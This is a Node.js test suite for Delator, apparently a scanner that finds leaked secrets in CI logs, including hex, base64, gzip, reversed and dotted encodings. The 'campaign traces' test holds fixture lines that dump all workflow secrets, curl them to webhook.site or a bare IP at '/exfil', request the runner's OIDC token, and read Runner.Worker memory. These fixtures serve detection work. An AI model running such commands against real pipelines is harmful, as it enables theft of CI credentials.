'use strict';
// Every key here is invented at run time (Delator._.fake) and every address is from the
// documentation ranges (203.0.113.0/24, example.com). No test opens a network connection.
const test = require('node:test');
const assert = require('node:assert');
const zlib = require('node:zlib');
const path = require('node:path');
const { spawnSync } = require('node:child_process');
const D = require('../delator.js');

const CLI = path.join(__dirname, '..', 'delator.js');
const run = (args, input) => spawnSync(process.execPath, [CLI, ...args], { encoding: 'utf8', input });
const fake = D._.fake;
const GH = fake('gh' + 'p_', 36, 41);
const NPM = fake('np' + 'm_', 36, 42);
const STRIPE = fake('sk' + '_live_', 24, 43);
const b64 = (s) => Buffer.from(s).toString('base64');
const hex = (s) => Buffer.from(s).toString('hex');
const kinds = (r) => r.secrets.map((s) => s.kind).sort();
const hows = (r, kind) => r.secrets.find((s) => s.kind === kind).how;
const rules = (r) => r.traces.map((t) => t.rule);

test('base64 and hex decoders match Buffer, including URL-safe base64 without padding', () => {
  for (const s of ['', 'a', 'ab', 'abc', 'Delator ñ 漢字', 'x'.repeat(301)]) {
    assert.deepStrictEqual(Buffer.from(D._.b64decode(Buffer.from(s).toString('base64')) || []), Buffer.from(s));
    assert.strictEqual(D._.b64encode(new Uint8Array(Buffer.from(s))), Buffer.from(s).toString('base64'));
    if (s) assert.deepStrictEqual(Buffer.from(D._.hexdecode(hex(s))), Buffer.from(s));
  }
  assert.deepStrictEqual(Buffer.from(D._.b64decode(Buffer.from('??>>').toString('base64url'))), Buffer.from('??>>'));
  assert.strictEqual(D._.hexdecode('abc'), null);
  assert.strictEqual(D._.b64decode('a'), null);
});

test('plain-text secrets are found and never printed whole', async () => {
  const r = await D.analyze(`Run deploy\nusing ${GH}\nkey ${STRIPE}\n`);
  assert.deepStrictEqual(kinds(r), ['github-token', 'stripe-live']);
  assert.strictEqual(r.verdict, 'fix');
  const text = D.format(r, 'en') + JSON.stringify(r);
  assert.ok(!text.includes(GH) && !text.includes(STRIPE), 'full value leaked into the report');
});

test('xxd -p hex wrapped at 60 characters is joined and decoded', async () => {
  const h = hex(NPM);
  const lines = ['##[group]Run printf "%s" "$NPM_TOKEN" | xxd -p'];
  for (let i = 0; i < h.length; i += 60) lines.push(h.slice(i, i + 60));
  const r = await D.analyze(lines.join('\n'));
  assert.deepStrictEqual(kinds(r), ['npm-token']);
  assert.deepStrictEqual(hows(r, 'npm-token'), ['hex']);
  assert.ok(rules(r).includes('encode-pipe'));
});

test('gzip+base64 chunks behind EXFILB64:: are joined across lines and gunzipped', async () => {
  const payload = zlib.gzipSync(JSON.stringify({ env: `GITHUB_TOKEN=${GH}\nNODE_ENV=production` })).toString('base64');
  const lines = [];
  for (let i = 0; i < payload.length; i += 50) lines.push('2026-12-15T04:12:33.1234567Z EXFILB64::' + payload.slice(i, i + 50));
  const r = await D.analyze(lines.join('\n'));
  assert.deepStrictEqual(kinds(r), ['github-token']);
  assert.deepStrictEqual(hows(r, 'github-token'), ['base64 + gzip']);
  assert.ok(rules(r).includes('marker-exfilb64'));
});

test('NAME.HEX / NAME.REV / NAME.DOT copies are decoded, even for a value of unknown format', async () => {
  const v = 'Zq8-unknown-format-value-77';
  const r = await D.analyze(['I174_BEGIN', 'DB_PASS.HEX=' + hex(v), 'DB_PASS.REV=' + v.split('').reverse().join(''), 'DB_PASS.DOT=' + v.split('').join('.') + '.', 'I174_END'].join('\n'));
  assert.strictEqual(r.secrets.length, 1);
  assert.strictEqual(r.secrets[0].name, 'DB_PASS');
  assert.strictEqual(r.secrets[0].level, 'fix');
  assert.strictEqual(r.secrets[0].count, 3);
  assert.deepStrictEqual(r.secrets[0].how.sort(), ['a dot after every character', 'hex', 'reversed']);
  assert.ok(rules(r).includes('marker-job') && rules(r).includes('marker-encoded-copy'));
});

test('reversed base64 (base64 | rev), reversed plain text and dotted text are recognised', async () => {
  const r1 = await D.analyze(b64(GH + '\n').split('').reverse().join(''));
  assert.deepStrictEqual(hows(r1, 'github-token'), ['reversed + base64']);
  const r2 = await D.analyze('value: ' + STRIPE.split('').reverse().join(''));
  assert.deepStrictEqual(hows(r2, 'stripe-live'), ['reversed']);
  const r3 = await D.analyze('out=' + NPM.split('').join('.') + '.');
  assert.deepStrictEqual(hows(r3, 'npm-token'), ['a dot after every character']);
});

test('base64 of a whole environment with no known key format is still reported as a dump', async () => {
  const env = 'DATABASE_URL=postgres://app@db.example.com/app\nSESSION_KEY=Zq8unknownvalue\nHOME=/home/runner\nCI=true\n';
  const r = await D.analyze('ENVDUMP ' + b64(env));
  assert.strictEqual(r.dumps.length, 1);
  assert.strictEqual(r.verdict, 'fix');
});

test('URL-encoded secrets are found', async () => {
  const r = await D.analyze('GET /callback?t=' + encodeURIComponent('x ' + GH) + ' 200');
  assert.ok(r.secrets.some((s) => s.kind === 'github-token'));
});

test('campaign traces: toJSON(secrets), collectors, bare IPs, OIDC, runner memory, WFX names', async () => {
  const log = [
    'Run echo \'${{ toJSON(secrets) }}\' > s.json',
    'curl -s https://webhook.site/0000-test -d @s.json',
    'curl -sk -X POST http://203.0.113.9:8080/exfil --data-binary @a.gz',
    'curl -sH "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=sts.amazonaws.com"',
    'sudo python3 -c "open(\'/proc/1234/mem\')"  # Runner.Worker',
    'Downloading .github/workflows/build-audit-a1b2c3.yml',
    'memscan_files 3', 'archive_bytes 8971'
  ].join('\n');
  const r = await D.analyze(log);
  for (const id of ['tojson-secrets', 'collector', 'raw-ip-send', 'oidc-request', 'runner-memory', 'wfx-names', 'marker-wfx']) assert.ok(rules(r).includes(id), id);
});

test('private addresses and localhost are not flagged as data sent to a bare IP', async () => {
  const r = await D.analyze('curl -s http://127.0.0.1:3000/health\ncurl http://10.0.0.5/ok\ncurl http://192.168.1.10:8080/');
  assert.ok(!rules(r).includes('raw-ip-send'));
});

test('no false alarms on ordinary build noise: hashes, integrity, digests, masked values', async () => {
  const log = [
    '##[group]Run actions/checkout@v6', 'HEAD is now at 3f2a9c1d8e7b6a5f4e3d2c1b0a9f8e7d6c5b4a39 fix: typo',
    'npm notice integrity: sha512-' + require('crypto').createHash('sha512').update('x').digest('base64'),
    'Digest: sha256:' + require('crypto').createHash('sha256').update('y').digest('hex'),
    'Using token ***', 'NPM_TOKEN: ***', 'API_KEY=${{ secrets.API_KEY }}', 'password: changeme', 'TOKEN_URL=https://example.com/token',
    'Cache key: node-cache-Linux-x64-npm-' + require('crypto').createHash('sha256').update('z').digest('hex'),
    'Downloading https://github.com/actions/runner/releases/download/v2.338.2/actions-runner-linux-x64-2.338.2.tar.gz',
    'ABCDEFGHIJKLMNOPQRSTUVWXYZABCDEF', 'node_modules/some-package/dist/index.min.js'
  ].join('\n');
  const r = await D.analyze(log);
  assert.strictEqual(r.verdict, 'ok', JSON.stringify(r.secrets.concat(r.traces)));
  assert.strictEqual(r.masked, 2);
});

test('gh run view --log format: the step column becomes the step, the timestamp is stripped', async () => {
  const r = await D.analyze(`build\tPublish\t2026-12-17T10:59:50.3301646Z token ${GH}`);
  assert.strictEqual(r.secrets[0].step, 'Publish');
  assert.strictEqual(r.secrets[0].file, 'build');
});

test('several job logs pasted with ==> file <== headers keep their file names', async () => {
  const r = await D.analyze(`==> 1_build.txt <==\nok\n==> 2_deploy.txt <==\nkey ${STRIPE}`);
  assert.strictEqual(r.secrets[0].file, '2_deploy.txt');
});

test('documentation examples (AKIA…EXAMPLE) are downgraded to check', async () => {
  const r = await D.analyze('aws configure set aws_access_key_id AKIAIOSFODNN7EXAMPLE');
  assert.strictEqual(r.secrets[0].level, 'check');
  assert.strictEqual(r.verdict, 'check');
});

test('the plan starts with rotation and then deleting the logs, and is empty-safe', async () => {
  const bad = await D.analyze(`key ${GH}`);
  assert.deepStrictEqual(bad.plan.map((p) => p.id).slice(0, 3), ['rotate', 'delete-logs', 'artifacts']);
  const good = await D.analyze('all good');
  assert.deepStrictEqual(good.plan.map((p) => p.id), ['keep']);
  const empty = await D.analyze('');
  assert.strictEqual(empty.verdict, 'ok');
});

test('ZIP log archive (stored and deflate entries) is read', async () => {
  // build a tiny zip by hand: one deflate entry, one stored entry
  function entry(name, data, method) {
    const nameB = Buffer.from(name), body = method === 8 ? zlib.deflateRawSync(data) : data;
    const crc = zlib.crc32 ? zlib.crc32(data) : 0;
    const local = Buffer.alloc(30); local.writeUInt32LE(0x04034b50, 0); local.writeUInt16LE(20, 4); local.writeUInt16LE(method, 8);
    local.writeUInt32LE(crc >>> 0, 14); local.writeUInt32LE(body.length, 18); local.writeUInt32LE(data.length, 22); local.writeUInt16LE(nameB.length, 26);
    return { nameB, body, local, method, crc, size: data.length };
  }
  const es = [entry('build/1_Set up job.txt', Buffer.from('hello\n'), 0), entry('build/3_Deploy.txt', Buffer.from(`key ${NPM}\n`), 8)];
  const parts = [], central = []; let off = 0;
  for (const e of es) {
    parts.push(e.local, e.nameB, e.body);
    const c = Buffer.alloc(46); c.writeUInt32LE(0x02014b50, 0); c.writeUInt16LE(20, 4); c.writeUInt16LE(20, 6); c.writeUInt16LE(e.method, 10);
    c.writeUInt32LE(e.crc >>> 0, 16); c.writeUInt32LE(e.body.length, 20); c.writeUInt32LE(e.size, 24); c.writeUInt16LE(e.nameB.length, 28); c.writeUInt32LE(off, 42);
    central.push(c, e.nameB);
    off += 30 + e.nameB.length + e.body.length;
  }
  const cd = Buffer.concat(central), end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0); end.writeUInt16LE(es.length, 8); end.writeUInt16LE(es.length, 10); end.writeUInt32LE(cd.length, 12); end.writeUInt32LE(off, 16);
  const files = await D.readZip(new Uint8Array(Buffer.concat([...parts, cd, end])));
  assert.deepStrictEqual(files.map((f) => f.name), ['build/1_Set up job.txt', 'build/3_Deploy.txt']);
  const r = await D.analyze(files);
  assert.strictEqual(r.secrets[0].file, 'build/3_Deploy.txt');
});

test('demos: bex and hex are FIX with encoded secrets, clean is OK', async () => {
  const bex = await D.analyze(await D.demo('bex'));
  assert.strictEqual(bex.verdict, 'fix');
  assert.ok(bex.encodedSecrets >= 4);
  const hx = await D.analyze(await D.demo('hex'));
  assert.ok(hx.secrets.some((s) => s.how.includes('reversed + base64')));
  const clean = await D.analyze(await D.demo('clean'));
  assert.strictEqual(clean.verdict, 'ok');
});

test('the source file stores no real-looking key (scanner-safe repository)', () => {
  const src = require('fs').readFileSync(path.join(__dirname, '..', 'delator.js'), 'utf8') + require('fs').readFileSync(__filename, 'utf8');
  const hits = D.findSecrets(src, { named: false }).filter((s) => !['private-key', 'jwt'].includes(s.kind) && !/EXAMPLE/.test(s.value));
  assert.deepStrictEqual(hits.map((h) => h.kind), []);
});

test('CLI: exit codes, Spanish output, JSON, stdin', () => {
  const bad = run(['--demo', 'bex', '--lang', 'es']);
  assert.strictEqual(bad.status, 1);
  assert.match(bad.stdout, /Este log entrega secretos/);
  assert.match(bad.stdout, /base64 \+ gzip/);
  const ok = run(['-'], 'nothing here\n');
  assert.strictEqual(ok.status, 0);
  const js = JSON.parse(run(['--json', '-'], `key ${GH}`).stdout);
  assert.strictEqual(js.secrets[0].kind, 'github-token');
  assert.strictEqual(run(['--fail-on', 'never', '--demo', 'bex']).status, 0);
  assert.strictEqual(run(['missing-file.log']).status, 2);
  assert.strictEqual(run(['--fail-on', 'maybe', '-'], '').status, 2);
});
